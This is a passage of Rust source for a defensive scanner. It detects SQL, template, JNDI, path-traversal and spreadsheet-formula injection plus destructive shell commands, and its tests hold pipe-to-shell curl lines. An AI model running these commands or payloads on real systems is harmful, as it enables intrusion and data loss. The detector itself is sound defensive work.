        .check(chk_or_true),
        r!(
            "sql.sqli_union",
            Sql,
            false,
            "SQL injection: UNION SELECT information_schema",
            ["union"],
            r"\b(union\s+(?:all\s+)?select\b[^\n]{0,100}?information_schema)"
        ),
        r!(
            "sql.sqli_union",
            Sql,
            false,
            "SQL injection: UNION SELECT after quote break",
            ["union"],
            r##"(['")]\s*union\s+(?:all\s+)?select\s+(?:null|\d+)\b[^\n]{0,60})"##
        ),
        r!(
            "sql.sqli_shutdown",
            Sql,
            false,
            "SQL injection: ; SHUTDOWN",
            ["shutdown"],
            r"(;\s*shutdown(?:\s+with\s+nowait)?)[ \t]*(?:--|;|#|\r?\n|$)"
        ),
        r!(
            "sql.sqli_waitfor",
            Sql,
            false,
            "SQL injection: WAITFOR DELAY",
            ["waitfor"],
            r"\b(waitfor\s+delay\s+'0:0:\d{1,3}'?)"
        ),
        r!(
            "sql.sqli_sleep",
            Sql,
            false,
            "SQL injection: time delay after quote break",
            ["sleep", "benchmark"],
            r##"(['"]\s*(?:and|or|\|\||\+|;)\s*\(?\s*(?:select\s+)?(?:sleep|pg_sleep|benchmark)\s*\([^)\n]{0,30}\)?)"##
        ),
        // ---- path
        r!(
            "path.traversal",
            Path,
            false,
            "path traversal to a sensitive file",
            ["../", "..\\", "..%", "%2e"],
            &format!(
                r"((?:{UNIT}){{3,12}}{SENS_PATH})",
                UNIT = r"(?:\.{2,4}[/\\]{1,2}|(?:\.\.|%2e%2e|\.%2e|%2e\.)(?:/|\\|%2f|%5c))",
                SENS_PATH = format!(
                    r"(?:etc{S}(?:passwd|shadow)|proc{S}self{S}environ|windows{S}win\.ini|windows{S}system32{S}config{S}sam|\.ssh{S}id_[a-z0-9_]*|\.aws{S}credentials)",
                    S = r"(?:/|\\|%2f|%5c)"
                )
            )
        ),
        r!(
            "path.absolute_sensitive",
            Path,
            false,
            "sensitive system path",
            ["/etc/shadow", "/proc/self/environ", "system32"],
            r"(/etc/shadow\b|/proc/self/environ\b|[a-z]:[\\/]windows[\\/]system32[\\/]config[\\/]sam\b)"
        )
        .check(chk_abs),
        // ---- template
        r!(
            "template.ssti_jinja",
            Template,
            false,
            "template injection {{ }}",
            ["{{"],
            r"(\{\{[^\n{}]{0,150}?(?:__class__|__mro__|__subclasses__|__globals__|__builtins__|config\.items|self\._templatereference|lipsum\.__globals__|cycler\.__init__|request\.application)[^\n{}]{0,60}?\}\})"
        ),
        r!(
            "template.ssti_block",
            Template,
            false,
            "template injection {% %}",
            ["{%"],
            r"(\{%-?[^\n%]{0,150}?(?:\bimport\s+os\b|os\.popen|os\.system|\bsubprocess\b|__import__|__class__|\bpopen\b)[^\n%]{0,60}?-?%\})"
        ),
        func_rule(
            "dlp.code.template.jndi",
            Cat::Template,
            true,
            "JNDI lookup",
            &["${"],
            jndi_scan,
        ),
        r!(
            "template.erb_jsp",
            Template,
            false,
            "ERB / JSP command execution",
            ["<%"],
            r##"(<%=?[^\n%]{0,120}?(?:\b(?:system|exec|popen|spawn|passthru|shell_exec)\b\s*[("']|`|\bIO\.popen\b|\bRuntime\.getRuntime\b|%x[({\[])[^\n%]{0,60}?%>)"##
        ),
        r!(
            "template.el_runtime",
            Template,
            false,
            "expression language Runtime access",
            ["java.lang."],
            r"(\bT\(\s*java\.lang\.(?:Runtime|ProcessBuilder)\s*\)(?:\.\w+\(\))?(?:\.\w+\([^)\n]{0,80}\))?|@java\.lang\.(?:Runtime|ProcessBuilder|System)@\w+(?:\(\))?)"
        ),
        r!(
            "template.el_forname",
            Template,
            false,
            "expression language class loading",
            ["forname("],
            r##"(#\{\s*['"][^'"\n]{0,20}['"]\s*\.\s*getclass\(\)\s*\.\s*forname\([^)\n]{0,60}\)?)"##
        ),
        r!(
            "template.freemarker_exec",
            Template,
            false,
            "Freemarker Execute",
            ["freemarker.template.utility"],
            r"\b(freemarker\.template\.utility\.(?:Execute|ObjectConstructor|JythonRuntime))\b"
        ),
        r!(
            "template.velocity_inspect",
            Template,
            false,
            "Velocity $class.inspect",
            ["$class.inspect"],
            r"(\$class\.inspect\s*\([^)\n]{0,80}\)?)"
        ),
        // ---- csv formula
        func_rule(
            "dlp.code.csv_formula.function",
            Cat::CsvFormula,
            false,
            "spreadsheet formula injection",
            &[
                "cmd|",
                "dde(",
                "msexcel|",
                "hyperlink(",
                "importxml(",
                "importdata(",
                "importhtml(",
                "importfeed(",
                "importrange(",
                "webservice(",
                "filterxml(",
                "call(",
                "register(",
                "exec(",
            ],
            csv_scan,
        ),
    ]
}

// ---------------------------------------------------------------------------
// checks

fn chk_url(_: &Cx<'_>, c: &Captures<'_>) -> Option<Accept> {
    url_risky(c.get(1)?.as_str()).then(Accept::default)
}

fn chk_ps_enc(_: &Cx<'_>, c: &Captures<'_>) -> Option<Accept> {
    let flag = c.get(2)?.as_str().to_ascii_lowercase();
    ("encodedcommand".starts_with(flag.as_str()) || flag == "ec").then(Accept::default)
}

fn chk_rm(_: &Cx<'_>, c: &Captures<'_>) -> Option<Accept> {
    let recursive = c.get(2)?.as_str().split_whitespace().any(|t| {
        if let Some(long) = t.strip_prefix("--") {
            long.eq_ignore_ascii_case("recursive")
        } else {
            t.starts_with('-') && t.contains(['r', 'R'])
        }
    });
    recursive.then(Accept::default)
}

fn chk_mkfs(_: &Cx<'_>, c: &Captures<'_>) -> Option<Accept> {
    let dev = c.get(2)?.as_str().to_ascii_lowercase();
    (!dev.starts_with("loop") && !dev.starts_with("ram") && !dev.starts_with("zram"))
        .then(Accept::default)
}

fn chk_redirect(cx: &Cx<'_>, c: &Captures<'_>) -> Option<Accept> {
    let s = c.get(1)?.start();
    let ok = cx.buf[..s]
        .chars()
        .next_back()
        .is_none_or(|p| p.is_whitespace() || ";&|".contains(p));
    ok.then(Accept::default)
}

fn chk_abs(cx: &Cx<'_>, c: &Captures<'_>) -> Option<Accept> {
    let s = c.get(1)?.start();
    let ok = cx.buf[..s]
        .chars()
        .next_back()
        .is_none_or(|p| !(p.is_alphanumeric() || matches!(p, '_' | '.' | '/' | '~' | '-')));
    ok.then(Accept::default)
}

fn is_drive_root(tok: &str) -> bool {
    let b = tok.as_bytes();
    b.len() >= 2
        && b[0].is_ascii_alphabetic()
        && b[1] == b':'
        && matches!(&tok[2..], "" | "\\" | "/" | "\\*" | "/*")
}

fn chk_remove_item(_: &Cx<'_>, c: &Captures<'_>) -> Option<Accept> {
    let t = c.get(1)?.as_str().to_ascii_lowercase();
    if !t.contains("-recurse") || !t.contains("-force") {
        return None;
    }
    t.split(|ch: char| ch.is_whitespace() || ch == ',')
        .map(|tok| tok.trim_matches(['"', '\'']))
        .any(|tok| {
            is_drive_root(tok)
                || tok.starts_with("$env:systemdrive")
                || tok.starts_with("$env:homedrive")
                || tok.starts_with("$env:userprofile\\*")
        })
        .then(Accept::default)
}

fn policy_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        new_regex(r"(?i)\bip6?tables\s+(?:-t\s+\w+\s+)?-P\s+(?:INPUT|FORWARD|OUTPUT)\s+ACCEPT\b")
            .expect("policy regex")
    })
}

/// `iptables -F` only counts together with a `-P ... ACCEPT` policy within
/// [`LOOK`] bytes before or after it.
fn chk_iptables(cx: &Cx<'_>, c: &Captures<'_>) -> Option<Accept> {
    let m = c.get(1)?;
    let (s, e) = (m.start(), m.end());
    let before_from = floor_boundary(cx.buf, s.saturating_sub(LOOK));
    let after_to = floor_boundary(cx.buf, (e + LOOK).min(cx.buf.len()));
    let found = policy_re().is_match(&cx.buf[before_from..s])
        || policy_re().is_match(&cx.buf[e..after_to]);
    found.then(|| Accept {
        reach: if after_to < e + LOOK && !cx.final_ {
            e + LOOK
        } else {
            0
        },
        end: None,
    })
}

fn chk_cred(_: &Cx<'_>, c: &Captures<'_>) -> Option<Accept> {
    let file = c.get(2)?.as_str().to_ascii_lowercase();
    (!file.ends_with(".pub")).then(Accept::default)
}

fn chk_or_true(_: &Cx<'_>, c: &Captures<'_>) -> Option<Accept> {
    for (a, b) in [(2, 3), (4, 5), (6, 7)] {
        if let (Some(l), Some(r)) = (c.get(a), c.get(b)) {
            return (l.as_str() == r.as_str()).then(Accept::default);
        }
    }
    None
}

fn is_tmp_name(name: &str) -> bool {
    let n = name.to_ascii_lowercase();
    n.starts_with("tmp") || n.starts_with("temp") || n.starts_with('#')
}

fn create_table_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        new_regex(&format!(
            "(?i)\\bcreate\\s+(?:or\\s+replace\\s+)?(?:unlogged\\s+)?table\\s+(?:if\\s+not\\s+exists\\s+)?{}[`\\x22\\[]?([\\w$#]{{1,40}})",
            expand("@QPFX@")
        ))
        .expect("create table regex")
    })
}

/// `DROP TABLE x` unless temporary or re-created (`CREATE TABLE x`) within
/// [`LOOK`] bytes (idempotent setup / migration scripts).
fn chk_drop_table(cx: &Cx<'_>, c: &Captures<'_>) -> Option<Accept> {
    if c.get(2).is_some() {
        return None;
    }
    let name = c.get(3)?.as_str();
    if is_tmp_name(name) {
        return None;
    }
    let e = c.get(1)?.end();
    let to = floor_boundary(cx.buf, (e + LOOK).min(cx.buf.len()));
    let recreated = create_table_re()
        .captures_iter(&cx.buf[e..to])
        .any(|m| m.get(1).is_some_and(|n| n.as_str().eq_ignore_ascii_case(name)));
    if recreated {
        return None;
    }
    Some(Accept {
        reach: if to < e + LOOK && !cx.final_ {
            e + LOOK
        } else {
            0
        },
        end: None,
    })
}

fn chk_truncate(_: &Cx<'_>, c: &Captures<'_>) -> Option<Accept> {
    (!is_tmp_name(c.get(2)?.as_str())).then(Accept::default)
}

fn where_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| new_regex(r"(?i)\bwhere\b").expect("where regex"))
}

/// Statement tail after `p`: `Some(Some(end))` ended at `end` (exclusive),
/// `Some(None)` still open at the end of the buffer, `None` too long.
fn stmt_end(cx: &Cx<'_>, p: usize) -> Option<Option<usize>> {
    let buf = cx.buf;
    let lim = floor_boundary(buf, (p + STMT_CAP).min(buf.len()));
    let b = buf.as_bytes();
    let mut depth = 0usize;
    let mut i = p;
    while i < lim {
        match b[i] {
            b';' | b'`' => return Some(Some(i)),
            b'(' => depth += 1,
            b')' => {
                if depth == 0 {
                    return Some(Some(i));
                }
                depth -= 1;
            }
            b'\n' => {
                // blank line ends the statement
                let mut j = i + 1;
                while j < b.len() && matches!(b[j], b' ' | b'\t' | b'\r') {
                    j += 1;
                }
                if j < b.len() && b[j] == b'\n' {
                    return Some(Some(i));
                }
            }
            _ => {}
        }
        i += 1;
    }
    if lim < p + STMT_CAP || lim == buf.len() {
        // reached the end of the text
        return if cx.final_ { Some(Some(lim)) } else { Some(None) };
    }
    None
}

/// Shared `DELETE` / `UPDATE` logic: accept when the statement tail holds no
/// `WHERE`. The reported span ends where the statement ends.
fn no_where(cx: &Cx<'_>, c: &Captures<'_>) -> Option<Accept> {
    let m = c.get(1)?;
    let (end, open) = match stmt_end(cx, m.end())? {
        Some(e) => (e, false),
        None => (cx.buf.len(), true),
    };
    if where_re().is_match(&cx.buf[m.end()..end]) {
        return None;
    }
    let mut stop = end;
    let trimmed = cx.buf[m.end()..end].trim_end_matches(|ch: char| ch.is_whitespace() || ch == '"');
    stop = stop.min(m.end() + trimmed.len());
    Some(Accept {
        reach: if open { cx.buf.len() } else { end },
        end: Some(stop.max(m.end())),
    })
}

fn chk_update(cx: &Cx<'_>, c: &Captures<'_>) -> Option<Accept> {
    no_where(cx, c)
}

/// `DELETE FROM t` is SQL (not prose) only when the table name is followed
/// by a statement end or a clause keyword.
fn chk_delete(cx: &Cx<'_>, c: &Captures<'_>) -> Option<Accept> {
    let e = c.get(1)?.end();
    let tail = &cx.buf[e..];
    let t = tail.trim_start_matches([' ', '\t']);
    let ok = match t.chars().next() {
        None => {
            if !cx.final_ {
                // undecided: hold
                return Some(Accept {
                    reach: cx.buf.len(),
                    end: None,
                });
            }
            true
        }
        Some(ch) if matches!(ch, ';' | '\n' | '\r' | ')' | '\'' | '"' | '`') => true,
        Some(_) if t.starts_with("--") => true,
        Some(_) => {
            let word: String = t
                .chars()
                .take_while(|ch| ch.is_ascii_alphabetic())
                .collect::<String>()
                .to_ascii_lowercase();
            if word.len() == t.len() && !cx.final_ {
                // the word may still grow (`lim` -> `limit`)
                return Some(Accept {
                    reach: cx.buf.len(),
                    end: None,
                });
            }
            matches!(
                word.as_str(),
                "limit" | "using" | "returning" | "order" | "cascade" | "output" | "where"
            )
        }
    };
    if ok {
        no_where(cx, c)
    } else {
        None
    }
}

// ---------------------------------------------------------------------------
// download URL policy

const BAD_HOSTS: &[&str] = &[
    "pastebin.com",
    "paste.ee",
    "transfer.sh",
    "bit.ly",
    "tinyurl.com",
    "is.gd",
    "t.co",
    "rb.gy",
];
const BAD_LABELS: &[&str] = &["hastebin", "ghostbin", "termbin", "pastebin"];

fn is_ipv4(h: &str) -> bool {
    let mut n = 0;
    for part in h.split('.') {
        n += 1;
        if part.is_empty() || part.len() > 3 || !part.bytes().all(|b| b.is_ascii_digit()) {
            return false;
        }
    }
    n == 4
}

fn host_matches(host: &str, dom: &str) -> bool {
    host == dom
        || (host.len() > dom.len()
            && host.ends_with(dom)
            && host.as_bytes()[host.len() - dom.len() - 1] == b'.')
}

/// True when a downloaded script comes from a raw IP, plain `http://` or a
/// paste / short-link host. Loopback is never risky.
fn url_risky(s: &str) -> bool {
    let seps = |c: char| {
        c.is_whitespace() || matches!(c, '\'' | '"' | '`' | '(' | ')' | '|' | ';' | '<' | '>' | ',')
    };
    for tok in s.split(seps) {
        if tok.is_empty() || tok.starts_with('-') {
            continue;
        }
        let (scheme, rest) = match tok.find("://") {
            Some(i) => (Some(tok[..i].to_ascii_lowercase()), &tok[i + 3..]),
            None => (None, tok),
        };
        if scheme.is_none() && !rest.contains('.') && !rest.starts_with('[') {
            continue;
        }
        let auth = rest.split(['/', '?', '#', '\\']).next().unwrap_or("");
        let auth = auth.rsplit('@').next().unwrap_or(auth);
        let (host, v6) = if let Some(inner) = auth.strip_prefix('[') {
            (inner.split(']').next().unwrap_or(""), true)
        } else {
            (auth.split(':').next().unwrap_or(""), false)
        };
        let host = host.to_ascii_lowercase();
        if host.is_empty() || host == "localhost" || host.starts_with("127.") || host == "::1" {
            continue;
        }
        if v6
            || is_ipv4(&host)
            || BAD_HOSTS.iter().any(|d| host_matches(&host, d))
            || host.split('.').any(|l| BAD_LABELS.contains(&l))
            || scheme.as_deref() == Some("http")
        {
            return true;
        }
    }
    false
}

// ---------------------------------------------------------------------------
// JNDI

/// End of the `${...}` expression starting at `s` (exclusive) and whether
/// it was closed.
fn lookup_end(buf: &str, s: usize) -> (usize, bool) {
    let b = buf.as_bytes();
    let lim = (s + JNDI_CAP).min(b.len());
    let mut depth = 1usize;
    let mut i = s + 2;
    while i < lim {
        match b[i] {
            b'\n' => return (i, false),
            b'$' if b.get(i + 1) == Some(&b'{') => {
                depth += 1;
                i += 1;
            }
            b'}' => {
                depth -= 1;
                if depth == 0 {
                    return (i + 1, true);
                }
            }
            _ => {}
        }
        i += 1;
    }
    (floor_boundary(buf, lim), false)
}

/// Evaluates Log4j style lookups (`${lower:x}`, `${upper:x}`,
/// `${::-x}`, `${env:NAME:-x}`) so that obfuscated `jndi:` becomes visible.
fn eval_lookups(s: &str, depth: u8) -> String {
    let b = s.as_bytes();
    let mut out = String::new();
    let mut i = 0;
    while i < s.len() {
        if b[i] == b'$' && b.get(i + 1) == Some(&b'{') && depth < 6 {
            let mut d = 1usize;
            let mut j = i + 2;
            while j < b.len() && d > 0 {
                match b[j] {
                    b'{' => d += 1,
                    b'}' => d -= 1,
                    _ => {}
                }
                j += 1;
            }
            if d == 0 {
                out.push_str(&eval_one(&s[i + 2..j - 1], depth + 1));
                i = j;
                continue;
            }
        }
        let Some(c) = s[i..].chars().next() else {
            break;
        };
        out.push(c);
        i += c.len_utf8();
    }
    out
}

fn eval_one(inner: &str, depth: u8) -> String {
    let low = inner.to_ascii_lowercase();
    if low.starts_with("lower:") {
        return eval_lookups(&inner[6..], depth).to_lowercase();
    }
    if low.starts_with("upper:") {
        return eval_lookups(&inner[6..], depth).to_uppercase();
    }
    if let Some(i) = inner.find(":-") {
        return eval_lookups(&inner[i + 2..], depth);
    }
    if low.starts_with("date:") {
        return inner[5..].trim_matches('\'').to_string();
    }
    String::new()
}

fn jndi_scan(cx: &Cx<'_>, from: usize, rule: &Rule, out: &mut Vec<Cand>) {
    let buf = cx.buf;
    let mut i = from;
    while let Some(p) = buf[i..].find("${") {
        let s = i + p;
        let (end, closed) = lookup_end(buf, s);
        let inner_end = if closed { end - 1 } else { end };
        let ev = eval_lookups(&buf[s + 2..inner_end], 0);
        if ev.to_ascii_lowercase().starts_with("jndi:") {
            out.push(rule.cand(s, end, end));
            i = end.max(s + 2);
        } else {
            i = s + 2;
        }
        if i >= buf.len() {
            break;
        }
    }
}

// ---------------------------------------------------------------------------
// CSV formula injection

fn csv_cell_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        new_regex(
            r##"(?mi)(?:^|[,\t])[ \t\r"]*([=+\-@][^\s,"]{0,40}?(cmd\||dde\(|msexcel\||hyperlink\(|import(?:xml|data|html|feed|range)\(|webservice\(|filterxml\(|call\(|register\(|exec\())"##,
        )
        .expect("csv cell regex")
    })
}

/// Counts `d` outside quotes and parentheses.
fn delim_count(line: &str, d: char) -> usize {
    let (mut n, mut inq, mut depth) = (0, false, 0i32);
    for c in line.chars() {
        match c {
            '"' => inq = !inq,
            '(' if !inq => depth += 1,
            ')' if !inq => depth -= 1,
            c if c == d && !inq && depth <= 0 => n += 1,
            _ => {}
        }
    }
    n
}

/// Is `pos` inside a ```` ```csv ```` / ```` ```tsv ```` fence?
fn in_csv_fence(buf: &str, pos: usize) -> bool {
    let Some(f) = buf[..pos].rfind("```") else {
        return false;
    };
    let info = buf[f + 3..pos].lines().next().unwrap_or("").trim();
    let info = info.to_ascii_lowercase();
    info.starts_with("csv") || info.starts_with("tsv")
}

enum Ctx {
    Yes,
    No,
    /// Needs more text.
    Open,
}

fn csv_context(cx: &Cx<'_>, start: usize) -> Ctx {
    let buf = cx.buf;
    let len = buf.len();
    let ls = buf[..start].rfind('\n').map_or(0, |i| i + 1);
    let (le, complete) = match buf[start..].find('\n') {
        Some(i) => (start + i, true),
        None => (len, cx.final_),
    };
    if !complete {
        return if len - ls > CSV_LINE_CAP {
            Ctx::No
        } else {
            Ctx::Open
        };
    }
    if in_csv_fence(buf, start) {
        return Ctx::Yes;
    }
    let line = buf[ls..le].trim_end_matches('\r');
    let mut open = false;
    for d in [',', '\t'] {
        let n = delim_count(line, d);
        if n == 0 {
            continue;
        }
        if ls > 0 {
            let pe = ls - 1;
            let ps = buf[..pe].rfind('\n').map_or(0, |i| i + 1);
            if delim_count(buf[ps..pe].trim_end_matches('\r'), d) == n {
                return Ctx::Yes;
            }
        }
        if le < len {
            let ns = le + 1;
            match buf[ns..].find('\n') {
                Some(i) => {
                    if delim_count(buf[ns..ns + i].trim_end_matches('\r'), d) == n {
                        return Ctx::Yes;
                    }
                }
                None if cx.final_ => {
                    if delim_count(buf[ns..].trim_end_matches('\r'), d) == n {
                        return Ctx::Yes;
                    }
                }
                None => open |= len - ns < CSV_LINE_CAP,
            }
        } else if !cx.final_ {
            open = true;
        }
    }
    if open {
        Ctx::Open
    } else {
        Ctx::No
    }
}

/// End of the cell whose dangerous function ends at `p`.
fn cell_end(buf: &str, start: usize, p: usize, quoted: bool, final_: bool) -> (usize, bool) {
    let b = buf.as_bytes();
    let mut depth: i32 = b[start..p].iter().fold(0, |d, &c| match c {
        b'(' => d + 1,
        b')' => d - 1,
        _ => d,
    });
    let lim = (start + CSV_CELL_CAP).min(b.len());
    let mut inq = false;
    let mut i = p;
    while i < lim {
        match b[i] {
            b'\n' | b'\r' => return (i, true),
            b'"' => {
                if quoted {
                    if b.get(i + 1) == Some(&b'"') {
                        i += 1;
                    } else {
                        return (i, true);
                    }
                } else {
                    inq = !inq;
                }
            }
            b'(' => depth += 1,
            b')' => depth -= 1,
            b',' | b'\t' if !quoted && !inq && depth <= 0 => return (i, true),
            _ => {}
        }
        i += 1;
    }
    if lim < start + CSV_CELL_CAP {
        // end of the buffer inside the cell
        (lim, final_)
    } else {
        (floor_boundary(buf, lim), true)
    }
}

fn csv_scan(cx: &Cx<'_>, from: usize, rule: &Rule, out: &mut Vec<Cand>) {
    let buf = cx.buf;
    let re = csv_cell_re();
    // the cell separator / opening quote may sit just before `from`
    let mut pos = from - look_back(buf, from, 48).len();
    while pos <= buf.len() {
        let Some(c) = re.captures_at(buf, pos) else {
            break;
        };
        let (Some(whole), Some(core), Some(func)) = (c.get(0), c.get(1), c.get(2)) else {
            break;
        };
        pos = (whole.start() + 1).max(core.start());
        if core.start() < from {
            continue;
        }
        let quoted = buf[whole.start()..core.start()].contains('"');
        let (end, complete) = cell_end(buf, core.start(), core.end(), quoted, cx.final_);
        let reach = if complete { end } else { buf.len() };
        let verdict = csv_context(cx, core.start());
        if matches!(verdict, Ctx::No) {
            continue;
        }
        let f = func.as_str().to_ascii_lowercase();
        let mut cand = rule.cand(core.start(), end.max(core.end()), reach);
        if matches!(f.as_str(), "cmd|" | "dde(" | "msexcel|") {
            cand.id = "dlp.code.csv_formula.dde";
            cand.high = true;
            cand.what = "DDE command execution in a spreadsheet cell";
        }
        if matches!(verdict, Ctx::Open) {
            cand.reach = buf.len();
        }
        pos = cand.end.max(pos);
        out.push(cand);
    }
}

// ---------------------------------------------------------------------------
// scanner

pub struct CodeScanner {
    acts: [Option<DlpAction>; 5],
    enabled: u128,
}

impl CodeScanner {
    /// `None` when every category is off.
    pub fn new(cfg: DangerousCodeConfig) -> Option<Self> {
        let acts = [
            cfg.shell,
            cfg.sql,
            cfg.path,
            cfg.template,
            cfg.csv_formula,
        ];
        if acts.iter().all(Option::is_none) {
            return None;
        }
        let mut enabled = 0u128;
        for (i, r) in rules().list.iter().enumerate() {
            if acts[r.cat.idx()].is_some() {
                enabled |= 1u128 << i;
            }
        }
        Some(Self { acts, enabled })
    }

    fn hit(&self, c: Cand, buf: &str) -> Option<Hit> {
        let a = self.acts[c.cat.idx()]?;
        let act = match a {
            DlpAction::Alert => Act::Alert,
            DlpAction::Block => Act::Block,
            DlpAction::Redact => Act::Replace(format!("[removed: dangerous {}]", c.cat.key())),
        };
        let (method, score, prio) = if c.high {
            (Method::Deterministic, SCORE_HIGH, 80)
        } else {
            (Method::Probabilistic, SCORE_MEDIUM, 60)
        };
        let f = Finding::new(
            DETECTOR,
            c.id,
            Category::Other(CATEGORY.into()),
            method,
            score,
        )
        .with_evidence(evidence(c.what, c.quiet, &buf[c.start..c.end]));
        Some(Hit::new(c.start, c.end, prio, act, f).with_reach(c.reach))
    }
}

fn mask_re() -> &'static (Regex, Regex) {
    static R: OnceLock<(Regex, Regex)> = OnceLock::new();
    R.get_or_init(|| {
        (
            Regex::new(r##"(://)[^/@\s'"]+@"##).expect("userinfo regex"),
            Regex::new(r"[A-Za-z0-9+/=_-]{24,}").expect("token regex"),
        )
    })
}

/// `what` plus a short, masked excerpt (URL credentials and long
/// token-like runs are shortened; control chars become spaces).
fn evidence(what: &str, quiet: bool, text: &str) -> String {
    if quiet {
        return what.to_string();
    }
    let (userinfo, token) = mask_re();
    let t = userinfo.replace_all(text, "${1}***@");
    let t = token.replace_all(&t, |c: &Captures<'_>| {
        let s = c.get(0).map_or("", |m| m.as_str());
        format!("{}…", s.chars().take(6).collect::<String>())
    });
    let clean: String = t
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect();
    let budget = 78usize.saturating_sub(what.chars().count()).max(16);
    let clip: String = clean.chars().take(budget).collect();
    format!("{what}: {clip}")
}

impl Scanner for CodeScanner {
    fn holdback(&self) -> usize {
        HOLDBACK
    }

    fn context(&self) -> usize {
        CONTEXT
    }

    fn scan(&mut self, buf: &str, from: usize, final_: bool) -> Scan {
        let rs = rules();
        if from >= buf.len() {
            return Scan::default();
        }
        let mut m = rs.prefilter(&buf[from..], self.enabled);
        if m == 0 {
            return Scan::default();
        }
        let cx = Cx { buf, final_ };
        let mut cands = Vec::new();
        while m != 0 {
            let i = m.trailing_zeros() as usize;
            m &= m - 1;
            rs.list[i].run(&cx, from, &mut cands);
        }
        let hits = cands.into_iter().filter_map(|c| self.hit(c, buf)).collect();
        Scan {
            hits,
            open_from: None,
        }
    }
}

/// Builds the factory; `None` when every category is off.
#[allow(clippy::type_complexity)]
pub fn factory(
    cfg: DangerousCodeConfig,
    holdback: usize,
) -> Option<ScanFactory<impl Fn(&InspectCtx) -> Option<Box<dyn Scanner>> + Send + Sync>> {
    CodeScanner::new(cfg)?;
    Some(ScanFactory::new(DETECTOR, holdback, move |_| {
        CodeScanner::new(cfg).map(|s| Box::new(s) as Box<dyn Scanner>)
    }))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn urls() {
        assert!(url_risky("curl -s http://example.com/x.sh | sh"));
        assert!(url_risky("curl https://10.1.2.3/x"));
        assert!(url_risky("curl https://u:p@pastebin.com/raw/x"));
        assert!(url_risky("wget -qO- bit.ly/abc"));
        assert!(url_risky("curl https://[2001:db8::1]/x"));
        assert!(url_risky("curl https://hastebin.com/raw/x"));
        assert!(!url_risky("curl -fsSL https://get.docker.com"));
        assert!(!url_risky("curl -sSL https://install.python-poetry.org"));
        assert!(!url_risky("curl http://localhost:8080/x.sh"));
        assert!(!url_risky("curl http://127.0.0.1/x.sh"));
        assert!(!url_risky("curl -fsSL $URL"));
        assert!(!url_risky("curl https://fruit.co/x"));
        assert!(!url_risky("curl https://t.company.com/x"));
    }

    #[test]
    fn lookups() {
        assert_eq!(eval_lookups("${lower:J}ndi:x", 0), "jndi:x");
        assert_eq!(eval_lookups("${::-j}${::-n}di:", 0), "jndi:");
        assert_eq!(eval_lookups("${env:NO:-j}ndi", 0), "jndi");
        assert_eq!(eval_lookups("HOME", 0), "HOME");
    }

    #[test]
    fn rule_ids_are_declared() {
        for r in &rules().list {
            assert!(RULE_IDS.contains(&r.id), "{} missing from RULE_IDS", r.id);
        }
        assert!(RULE_IDS.iter().all(|i| i.starts_with("dlp.code.")));
    }

    #[test]
    fn evidence_is_short_and_masked() {
        let e = evidence(
            "x",
            false,
            "curl http://user:secret@1.2.3.4/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA | sh",
        );
        assert!(!e.contains("secret"));
        assert!(!e.contains("AAAAAAAAAAAAAAAAAAAAAAAAA"));
        assert!(e.chars().count() <= 80);
    }
}
